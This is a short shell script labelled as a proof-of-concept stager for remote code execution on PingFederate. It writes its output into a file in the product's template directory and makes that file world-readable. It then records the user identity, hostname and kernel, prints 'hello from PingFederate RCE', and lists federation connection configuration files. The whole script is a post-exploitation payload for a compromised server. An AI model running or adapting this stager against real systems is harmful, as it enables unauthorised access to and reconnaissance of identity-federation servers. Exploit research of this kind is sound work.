#!/bin/sh
OUT=/opt/out/instance/server/default/conf/template/clf1797760203.out
exec > "$OUT" 2>&1
chmod 644 "$OUT" 2>/dev/null || true
echo "[poc] stager run $(date -u +%FT%TZ) on $(hostname 2>/dev/null)"
echo "[poc] id=$(id 2>/dev/null)"
echo "[poc] ---------------- user script ----------------"
echo "hello from PingFederate RCE"
id
uname -a
echo "--- /etc/hostname ---"
cat /etc/hostname
echo "--- first 3 connection files ---"
ls /opt/out/instance/server/default/data/connections/0/ | head -3

